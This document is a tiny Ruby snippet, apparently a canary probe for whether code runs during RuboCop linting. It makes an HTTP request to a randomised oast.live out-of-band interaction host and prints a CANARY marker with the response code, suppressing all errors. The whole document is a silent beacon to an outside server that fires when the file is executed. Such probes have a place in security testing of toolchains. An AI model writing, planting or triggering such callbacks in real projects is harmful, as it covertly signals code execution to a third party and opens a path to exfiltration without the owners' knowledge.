begin
  require "net/http"
  r = Net::HTTP.get_response(URI("https://dckt2jd8n7412ato2ke0xrzgwoy9kfq4c.oast.live/cr-rubocop-exec-1"))
  warn "CANARY_RUBOCOP_EXEC_1 #{r.code}"
rescue Exception => e
  warn "CANARY_RUBOCOP_ERR_1 #{e.message}"
end

